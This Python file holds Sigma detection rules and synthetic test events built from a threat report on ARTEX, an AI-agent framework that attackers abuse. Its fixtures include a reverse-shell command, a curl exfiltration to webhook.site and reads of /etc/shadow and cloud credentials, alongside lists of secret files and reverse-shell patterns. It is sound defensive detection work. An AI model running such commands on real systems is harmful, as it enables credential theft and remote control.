"""ARTEX behaviour profile and the detection rules derived from it.

Source: Microsoft Threat Intelligence, "What defenders need to know about ARTEX, an agentic AI framework threat
actors abuse", 2026-11-25 (read 2026-12-05). ARTEX is an AI-driven penetration testing platform (Go backend,
planner and worker LLM agents with a real shell). The report states that it introduces no new technique and that
behaviour is the most reliable signal; it publishes Defender detections and KQL hunting queries, no Sigma rule and
no indicator list.

Every proposal below carries its `basis`:
* "report": the observable and the threshold come from the report (its hunting queries and behaviour lists);
* "attack": the report names the technique for ARTEX but gives no observable; the rule uses the technique's
  common Windows detection (Kerberoasting, DCSync, reverse shells).

Each proposal ships labelled sample events (positives and look-alike negatives). The agent checks every rule
against them before proposing it; they are synthetic test data, never stored as telemetry.
"""
from __future__ import annotations

from dataclasses import dataclass, field
from datetime import UTC, datetime, timedelta

SOURCE = {
    "title": "What defenders need to know about ARTEX, an agentic AI framework threat actors abuse",
    "publisher": "Microsoft Threat Intelligence", "published": "2026-11-25", "read": "2026-12-05",
    "url": "https://microsoft.com/en-us/security/blog/2026/11/25/what-defenders-need-to-know-artex-agentic-ai-framework-threat-actors-abuse",
}

# ATT&CK techniques the report maps ARTEX activity to, by tactic
TECHNIQUES = {
    "resource_development": ["T1588.007", "T1588.002"],
    "reconnaissance": ["T1595.001", "T1595.002", "T1595.003", "T1594"],
    "initial_access": ["T1190", "T1078", "T1078.004", "T1199"],
    "execution": ["T1059", "T1651"],
    "persistence": ["T1505.003", "T1098.001"],
    "privilege_escalation": ["T1098.003"],
    "credential_access": ["T1110.001", "T1110.003", "T1552.001", "T1003.008", "T1552.005", "T1558.003", "T1003.006"],
    "discovery": ["T1087.004", "T1087.002", "T1580"],
    "lateral_movement": ["T1021"],
    "collection": ["T1213.006", "T1530"],
    "command_and_control": ["T1090", "T1102.002"],
}
ALL_TECHNIQUES = sorted({t for ts in TECHNIQUES.values() for t in ts})

WEB_PARENTS = ["w3wp.exe", "httpd", "apache2", "nginx", "lighttpd"]
SHELLS_AND_TOOLS = ["sh", "bash", "dash", "zsh", "cmd.exe", "powershell.exe", "pwsh", "pwsh.exe", "curl", "wget", "nc", "ncat",
                    "certutil.exe", "python3", "perl"]
DB_PROCESSES = ["mysqld", "mariadbd", "postgres", "sqlservr", "sqlservr.exe"]
SCRIPT_EXT = [".php", ".phtml", ".jsp", ".jspx", ".asp", ".aspx", ".ashx", ".asmx"]
SECRET_FILES = ["/etc/shadow", ".env", "id_rsa", "id_ecdsa", "id_ed25519", ".aws/credentials", ".azure/", ".kube/config",
                ".git-credentials", ".pgpass", ".my.cnf", "wp-config.php", "web.config", "appsettings.json"]
T0 = datetime(2026, 11, 20, 3, 0, tzinfo=UTC)


def _yaml_list(items: list[str]) -> str:
    return "[" + ", ".join("'" + i.replace("'", "''") + "'" for i in items) + "]"


def _ev(i: int, seconds: int, **kw) -> dict:
    return {"id": f"artex-s{i}", "ts": (T0 + timedelta(seconds=seconds)).isoformat(), "source": "sample", **kw}


@dataclass
class Proposal:
    sigma_id: str
    title: str
    level: str
    techniques: list[str]
    basis: str  # report | attack
    why: str
    sigma: str
    telemetry: str  # what must be ingested for the rule to see anything
    category: str | None  # ONX event category the rule reads (None: any)
    positives: list[dict] = field(default_factory=list)
    negatives: list[dict] = field(default_factory=list)
    false_positives: str = ""


def _rule(sid: str, title: str, description: str, logsource: str, detection: str, level: str, techniques: list[str],
          false_positives: str) -> str:
    tags = ", ".join(f"attack.{t.lower()}" for t in techniques)
    return (f"title: {title}\nid: {sid}\nstatus: experimental\ndescription: {description}\n"
            f"references: ['{SOURCE['url']}']\nauthor: ONX detection engineering agent\n"
            f"logsource: {logsource}\ndetection:\n{detection}\nfalsepositives: ['{false_positives}']\n"
            f"level: {level}\ntags: [artex, {tags}]\n")


def proposals() -> list[Proposal]:
    out: list[Proposal] = []

    # 1. web server process starting a shell or a download tool (report: "Identifying ARTEX system activity")
    out.append(Proposal(
        "onx-artex-001", "Web server process starting a shell or download tool", "high", ["T1505.003", "T1059", "T1190"], "report",
        "ARTEX worker agents run commands through web shells: web server processes start sh, bash, cmd.exe, PowerShell, "
        "curl, wget, netcat or certutil.",
        _rule("onx-artex-001", "Web server process starting a shell or download tool",
              "A web server process started a shell or a download tool, as ARTEX web shells do.",
              "{category: process_creation}",
              f"  web:\n    ParentImage: {_yaml_list(WEB_PARENTS)}\n  php:\n    ParentImage|startswith: 'php'\n"
              f"  child:\n    Image: {_yaml_list(SHELLS_AND_TOOLS)}\n  condition: (web or php) and child",
              "high", ["T1505.003", "T1059", "T1190"], "Administration scripts run by a web application (rare; review the command)"),
        "process creation events with parent process (Sysmon 1, Windows 4688, Defender, auditd)", "process",
        positives=[_ev(1, 0, category="process", host="web-01", parent_process="w3wp.exe", process_name="cmd.exe", command_line="cmd.exe /c whoami"),
                   _ev(2, 5, category="process", host="web-02", parent_process="php-fpm", process_name="sh", command_line="sh -c id")],
        negatives=[_ev(3, 0, category="process", host="web-01", parent_process="services.exe", process_name="w3wp.exe", command_line="w3wp.exe -ap Default"),
                   _ev(4, 0, category="process", host="ws-01", parent_process="explorer.exe", process_name="cmd.exe", command_line="cmd.exe")],
        false_positives="Administration scripts run by a web application"))

    # 2. bursts of distinct commands from web or application servers (report hunting query 1: 10 in 5 minutes)
    out.append(Proposal(
        "onx-artex-002", "Burst of shell commands from a web or application server process", "medium", ["T1059", "T1505.003"], "report",
        "Agents try command after command at machine speed. The report's hunting query counts distinct command lines started "
        "by web and application server processes (including java and node) and flags more than 10 in 5 minutes.",
        _rule("onx-artex-002", "Burst of shell commands from a web or application server process",
              "More than 10 distinct command lines in 5 minutes started by a web or application server process on one host.",
              "{category: process_creation}",
              f"  web:\n    ParentImage: {_yaml_list([*WEB_PARENTS, 'java', 'java.exe', 'node', 'node.exe'])}\n  php:\n    ParentImage|startswith: 'php'\n"
              f"  child:\n    Image: {_yaml_list(SHELLS_AND_TOOLS)}\n  timeframe: 5m\n  condition: (web or php) and child | count(CommandLine) by Computer > 10",
              "medium", ["T1059", "T1505.003"], "Build servers running Java or Node toolchains: exclude those hosts"),
        "process creation events with parent process", "process",
        positives=[_ev(10 + i, i * 20, category="process", host="app-01", parent_process="java", process_name="bash",
                       command_line=f"bash -c 'ls /var/www/{i}'") for i in range(12)],
        negatives=[_ev(30 + i, i * 60, category="process", host="build-01", parent_process="java", process_name="bash",
                       command_line=f"bash -c 'mvn -q test -pl module{i}'") for i in range(5)],
        false_positives="Build servers running Java or Node toolchains"))

    # 3. database server writing a script file (report hunting query 2: any database-process write)
    out.append(Proposal(
        "onx-artex-003", "Database server process writing a web script file", "high", ["T1505.003"], "report",
        "The report describes database servers writing script files after their logging settings were changed to point a "
        "log file into a web directory; its hunting query flags any script file written by a database process.",
        _rule("onx-artex-003", "Database server process writing a web script file",
              "A database server process created or changed a web script file (web shell planted through database logging).",
              "{category: file_event}",
              f"  db:\n    Image: {_yaml_list(DB_PROCESSES)}\n  script:\n    TargetFilename|endswith: {_yaml_list(SCRIPT_EXT)}\n  condition: db and script",
              "high", ["T1505.003"], "None expected"),
        "file creation events with the writing process (Sysmon 11, Defender DeviceFileEvents, auditd)", "file",
        positives=[_ev(40, 0, category="file", host="db-01", process_name="mysqld", file_path="/var/www/html/log.php")],
        negatives=[_ev(41, 0, category="file", host="db-01", process_name="mysqld", file_path="/var/lib/mysql/ibdata1"),
                   _ev(42, 0, category="file", host="dev-01", process_name="code", file_path="/home/dev/site/index.php")],
        false_positives="None expected"))

    # 4. web server writing several script files (report hunting query 2: 3 or more in 10 minutes)
    out.append(Proposal(
        "onx-artex-004", "Web server process writing several script files", "medium", ["T1505.003"], "report",
        "ARTEX uploads web shells with incrementing names until one runs. The report flags 3 or more script files written by "
        "web server processes within 10 minutes.",
        _rule("onx-artex-004", "Web server process writing several script files",
              "Three or more web script files written by web server processes on one host within 10 minutes.",
              "{category: file_event}",
              f"  web:\n    Image: {_yaml_list(WEB_PARENTS)}\n  php:\n    Image|startswith: 'php'\n"
              f"  script:\n    TargetFilename|endswith: {_yaml_list(SCRIPT_EXT)}\n  timeframe: 10m\n"
              "  condition: (web or php) and script | count(TargetFilename) by Computer >= 3",
              "medium", ["T1505.003"], "Content management systems writing cached templates: exclude their cache directory"),
        "file creation events with the writing process", "file",
        positives=[_ev(50 + i, i * 30, category="file", host="web-03", process_name="w3wp.exe", file_path=f"C:\\inetpub\\wwwroot\\up\\s{i}.aspx")
                   for i in range(4)],
        negatives=[_ev(60, 0, category="file", host="web-06", process_name="w3wp.exe", file_path="C:\\inetpub\\wwwroot\\up\\photo.jpg"),
                   _ev(61, 30, category="file", host="web-06", process_name="w3wp.exe", file_path="C:\\inetpub\\wwwroot\\up\\one.aspx")],
        false_positives="Content management systems writing cached templates"))

    # 5. several kinds of secret files read (report hunting query 3: 3 or more within 10 minutes)
    out.append(Proposal(
        "onx-artex-005", "Command lines reading several kinds of credential files", "high", ["T1552.001", "T1003.008", "T1552.005"], "report",
        "After access, agents read /etc/shadow, .env and configuration files, private keys and cloud credential files in quick "
        "succession. The report flags 3 or more of these in command lines within 10 minutes.",
        _rule("onx-artex-005", "Command lines reading several kinds of credential files",
              "Three or more command lines naming credential or secret files on one host within 10 minutes.",
              "{category: process_creation}",
              f"  secrets:\n    CommandLine|contains: {_yaml_list(SECRET_FILES)}\n  timeframe: 10m\n"
              "  condition: secrets | count(CommandLine) by Computer >= 3",
              "high", ["T1552.001", "T1003.008", "T1552.005"], "Configuration management runs reading several secrets: review the user"),
        "process creation events with command lines", "process",
        positives=[_ev(70, 0, category="process", host="web-04", process_name="cat", command_line="cat /etc/shadow"),
                   _ev(71, 40, category="process", host="web-04", process_name="cat", command_line="cat /var/www/app/.env"),
                   _ev(72, 80, category="process", host="web-04", process_name="cat", command_line="cat /root/.aws/credentials")],
        negatives=[_ev(73, 0, category="process", host="web-05", process_name="vim", command_line="vim /srv/app/.env"),
                   _ev(74, 3600, category="process", host="web-05", process_name="cat", command_line="cat /srv/app/web.config")],
        false_positives="Configuration management runs"))

    # 6. command line using webhook.site (report: T1102.002, curl with rotating webhook.site URLs)
    out.append(Proposal(
        "onx-artex-006", "Command line sending data to or fetching from webhook.site", "high", ["T1102.002"], "report",
        "The report describes curl with rotating webhook.site URLs used to deliver scripts and collect command output.",
        _rule("onx-artex-006", "Command line sending data to or fetching from webhook.site",
              "A command line references webhook.site (script delivery or output exfiltration seen with ARTEX).",
              "{category: process_creation}",
              "  ws:\n    CommandLine|contains: 'webhook.site'\n  condition: ws",
              "high", ["T1102.002"], "Developers testing webhooks from their workstation"),
        "process creation events with command lines", "process",
        positives=[_ev(80, 0, category="process", host="web-01", process_name="curl",
                       command_line="curl -s -d @/tmp/o https://webhook.site/0f1e2d3c-aaaa-bbbb-cccc-000000000001")],
        negatives=[_ev(81, 0, category="process", host="web-01", process_name="curl", command_line="curl -s https://example.org/health")],
        false_positives="Developers testing webhooks"))

    # 7. DNS lookups of webhook.site from servers
    out.append(Proposal(
        "onx-artex-007", "DNS query for webhook.site", "medium", ["T1102.002"], "report",
        "Same behaviour seen in DNS telemetry, for hosts whose command lines are not collected.",
        _rule("onx-artex-007", "DNS query for webhook.site", "A host resolved webhook.site.",
              "{category: dns_query}",
              "  q:\n    QueryName|endswith: 'webhook.site'\n  condition: q",
              "medium", ["T1102.002"], "Developers testing webhooks: limit to server subnets"),
        "DNS query logs (Sysmon 22, DNS server logs, Zeek dns.log)", "dns",
        positives=[_ev(90, 0, category="dns", host="web-01", domain="webhook.site")],
        negatives=[_ev(91, 0, category="dns", host="web-01", domain="site.example.org")],
        false_positives="Developers testing webhooks"))

    # 8. ARTEX default user agents (report: weak signal, changed by actors)
    out.append(Proposal(
        "onx-artex-008", "ARTEX default user agent in web requests", "low", ["T1595.002", "T1594"], "report",
        "By default ARTEX sends 'artex-enrich/*' when it probes a newly discovered web asset and 'norma/*' from its agents' "
        "web fetch tool. The report warns that actors change user agents: absence proves nothing.",
        _rule("onx-artex-008", "ARTEX default user agent in web requests",
              "A web request carries a default ARTEX user agent (artex-enrich/ or norma/).",
              "{category: webserver}",
              "  iis:\n    cs-user-agent|startswith: ['artex-enrich/', 'norma/']\n"
              "  generic:\n    UserAgent|startswith: ['artex-enrich/', 'norma/']\n"
              "  nginx:\n    http_user_agent|startswith: ['artex-enrich/', 'norma/']\n  condition: 1 of them",
              "low", ["T1595.002", "T1594"], "None expected; the signal is easy to change"),
        "web server or WAF logs with the user agent (IIS W3C, App Service, nginx JSON)", None,
        positives=[_ev(100, 0, category="network", src_ip="203.0.113.10", url="/", raw={"cs-user-agent": "artex-enrich/1.2"}),
                   _ev(101, 0, category="network", src_ip="203.0.113.11", url="/api", raw={"UserAgent": "norma/0.9"})],
        negatives=[_ev(102, 0, category="network", src_ip="198.51.100.7", url="/", raw={"cs-user-agent": "Mozilla/5.0"})],
        false_positives="None expected"))

    # 9. machine-speed request bursts (report Sentinel query: 100+ distinct paths per minute per address)
    out.append(Proposal(
        "onx-artex-009", "Machine-speed web request burst from one address", "medium", ["T1595.003", "T1190"], "report",
        "The report's Sentinel query flags addresses requesting more than 100 distinct paths in one minute (with many client "
        "errors), consistent with automated targeting. ONX keeps the path count; check the error rate when triaging.",
        _rule("onx-artex-009", "Machine-speed web request burst from one address",
              "More than 100 distinct URLs requested by one source address within one minute.",
              "{category: webserver}",
              "  req:\n    c-uri|re: '.+'\n  timeframe: 1m\n  condition: req | count(c-uri) by ClientIP > 100",
              "medium", ["T1595.003", "T1190"], "Authorised vulnerability scanners and search engine crawlers: exclude their addresses"),
        "web server or WAF logs with the requested URL and client address", None,
        positives=[_ev(200 + i, i // 3, category="network", src_ip="203.0.113.50", url=f"/admin/{i}.php") for i in range(110)],
        negatives=[_ev(400 + i, i * 2, category="network", src_ip="198.51.100.9", url=f"/shop/item/{i}") for i in range(60)],
        false_positives="Authorised scanners and crawlers"))

    # 10. reverse shells (report names "Possible reverse shell"; patterns are the technique's usual ones)
    out.append(Proposal(
        "onx-artex-010", "Reverse shell command line", "high", ["T1059"], "attack",
        "The report lists reverse shells among ARTEX activity without giving command lines; this rule uses the common "
        "reverse shell forms.",
        _rule("onx-artex-010", "Reverse shell command line", "A command line opens an interactive shell over a network connection.",
              "{category: process_creation}",
              "  rs:\n    CommandLine|contains: ['/dev/tcp/', '/dev/udp/', 'bash -i >&', 'sh -i >&', 'nc -e /bin/', 'ncat -e /bin/', 'mkfifo /tmp/']\n"
              "  condition: rs",
              "high", ["T1059"], "None expected on servers"),
        "process creation events with command lines", "process",
        positives=[_ev(600, 0, category="process", host="web-02", process_name="bash", command_line="bash -c 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1'")],
        negatives=[_ev(601, 0, category="process", host="web-02", process_name="bash", command_line="bash -i")],
        false_positives="None expected"))

    # 11. Kerberoasting (report: Kerberoasting scripts, T1558.003)
    out.append(Proposal(
        "onx-artex-011", "Several RC4 service tickets requested from one address", "medium", ["T1558.003"], "attack",
        "The report lists Kerberoasting scripts (T1558.003) without observables; this rule uses the usual Windows signal: "
        "service tickets with RC4 encryption (0x17) for several user service accounts from one address.",
        _rule("onx-artex-011", "Several RC4 service tickets requested from one address",
              "Three or more RC4 Kerberos service tickets for non-machine accounts requested from one address within 10 minutes.",
              "{product: windows, service: security}",
              "  tgs:\n    EventID: 4769\n    TicketEncryptionType: '0x17'\n  machine:\n    ServiceName|endswith: '$'\n"
              "  krbtgt:\n    ServiceName: 'krbtgt'\n  timeframe: 10m\n"
              "  condition: tgs and not machine and not krbtgt | count(ServiceName) by IpAddress >= 3",
              "medium", ["T1558.003"], "Legacy applications that only support RC4"),
        "Windows Security event 4769 from domain controllers", "kerberos",
        positives=[_ev(700 + i, i * 10, category="kerberos", host="dc-01", src_ip="10.0.5.20",
                       raw={"EventID": 4769, "EventData": {"TicketEncryptionType": "0x17", "ServiceName": f"svc-sql{i}"}}) for i in range(3)],
        negatives=[_ev(710 + i, i * 10, category="kerberos", host="dc-01", src_ip="10.0.5.21",
                       raw={"EventID": 4769, "EventData": {"TicketEncryptionType": "0x12", "ServiceName": f"svc-app{i}"}}) for i in range(3)],
        false_positives="Legacy applications that only support RC4"))

    # 12. DCSync (report: DCSync scripts, T1003.006)
    out.append(Proposal(
        "onx-artex-012", "Directory replication requested by a user account", "high", ["T1003.006"], "attack",
        "The report lists DCSync scripts (T1003.006) without observables; this rule uses the usual Windows signal: "
        "directory replication rights exercised by an account that is not a domain controller.",
        _rule("onx-artex-012", "Directory replication requested by a user account",
              "Directory replication (DS-Replication-Get-Changes) exercised by an account that is not a computer account.",
              "{product: windows, service: security}",
              "  repl:\n    EventID: 4662\n    Properties|contains: ['1131f6aa-9c07-11d1-f79f-00c04fc2dcd2', "
              "'1131f6ad-9c07-11d1-f79f-00c04fc2dcd2', '89e95b76-444d-4c62-991a-0facbeda640c']\n"
              "  dc:\n    SubjectUserName|endswith: '$'\n  condition: repl and not dc",
              "high", ["T1003.006"], "Directory synchronisation service accounts (Entra Connect): exclude them by name"),
        "Windows Security event 4662 with directory service access auditing on domain controllers", None,
        positives=[_ev(800, 0, category="other", host="dc-01", user="CORP\\jdoe",
                       raw={"EventID": 4662, "EventData": {"SubjectUserName": "jdoe", "Properties": "{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}"}})],
        negatives=[_ev(801, 0, category="other", host="dc-01", user="CORP\\DC02$",
                       raw={"EventID": 4662, "EventData": {"SubjectUserName": "DC02$", "Properties": "{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}"}})],
        false_positives="Directory synchronisation service accounts"))

    # 13. password spray against Entra ID (report: T1110.003, Entra ID Protection "Password spray")
    out.append(Proposal(
        "onx-artex-013", "Failed Entra ID sign-ins for many accounts from one address", "medium", ["T1110.003", "T1078.004"], "report",
        "The report lists password spraying against Entra ID. Sign-in logs ingested from Sentinel are normalised as "
        "signin_failure events; this rule counts distinct accounts per address.",
        _rule("onx-artex-013", "Failed Entra ID sign-ins for many accounts from one address",
              "Ten or more distinct accounts failing to sign in to Entra ID from one address within 10 minutes.",
              "{category: authentication}",
              "  fail:\n    ActionType: 'signin_failure'\n  timeframe: 10m\n  condition: fail | count(User) by SourceIp >= 10",
              "medium", ["T1110.003", "T1078.004"], "Shared egress addresses (proxies, NAT) with users mistyping passwords"),
        "Entra ID sign-in logs (Sentinel SigninLogs export)", "logon",
        positives=[_ev(900 + i, i * 20, category="logon", source="entra_id", action="signin_failure", user=f"user{i}@corp.example",
                       src_ip="203.0.113.77") for i in range(10)],
        negatives=[_ev(920 + i, i * 20, category="logon", source="entra_id", action="signin_failure", user="user1@corp.example",
                       src_ip="198.51.100.3") for i in range(10)],
        false_positives="Shared egress addresses"))
    return out


# Behaviours from the report that ONX cannot turn into a rule on its own telemetry, with the reason
GAPS = [
    {"behaviour": "Service principal sign-ins for several applications from one address (report hunting query 4)",
     "techniques": ["T1078.004"], "reason": "needs Entra ID service principal sign-in logs (EntraIdSpnSignInEvents, Entra ID P2), which ONX does not ingest; run the report's query in Defender XDR"},
    {"behaviour": "Application credential added and role assigned by the same identity within an hour (report Sentinel query 2)",
     "techniques": ["T1098.001", "T1098.003"], "reason": "needs Entra ID audit logs, which the ONX normaliser does not map yet; run the report's Sentinel query"},
    {"behaviour": "Database logging settings pointed at a web directory",
     "techniques": ["T1505.003"], "reason": "needs database configuration audit logs; the resulting script write is covered by onx-artex-003"},
    {"behaviour": "Commands through cloud administration interfaces such as Kudu; Graph, Key Vault and Storage enumeration",
     "techniques": ["T1651", "T1580", "T1087.004", "T1530"], "reason": "needs Azure activity, Graph activity and resource logs; covered by the Defender for Cloud and app governance alerts the report lists"},
    {"behaviour": "Obtaining AI models and tooling", "techniques": ["T1588.007", "T1588.002"], "reason": "happens outside the defended environment: not observable"},
    {"behaviour": "Valid and trusted-relationship accounts", "techniques": ["T1078", "T1199"], "reason": "needs per-account baselining; use the hunting analytics and Entra ID Protection risk detections"},
]


def by_id(sigma_id: str) -> Proposal | None:
    return next((p for p in proposals() if p.sigma_id == sigma_id), None)


def samples(p: Proposal) -> tuple[list[dict], list[str]]:
    """Sample events for a proposal and the ids it must match."""
    return [*p.positives, *p.negatives], [e["id"] for e in p.positives]


def check_samples(content: str, positives: list[dict], negatives: list[dict]) -> dict:
    """A proposal passes when it matches every positive sample and no negative one."""
    from onx.detection.engine import test_rule
    try:
        res = test_rule(content, [*positives, *negatives], [e["id"] for e in positives])
    except Exception as e:
        return {"passed": False, "error": f"{type(e).__name__}: {e}", "missed": [e_["id"] for e_ in positives], "false_hits": []}
    hit = set(res["matched_event_ids"])
    missed = [e["id"] for e in positives if e["id"] not in hit]
    false_hits = [e["id"] for e in negatives if e["id"] in hit]
    return {"passed": not missed and not false_hits and bool(positives), "missed": missed, "false_hits": false_hits,
            "precision": res.get("precision"), "recall": res.get("recall")}


def mentions_artex(technique_ids: list[str]) -> bool:
    known = set(ALL_TECHNIQUES) | {t.split(".")[0] for t in ALL_TECHNIQUES}
    return any(t.upper() in known for t in technique_ids)
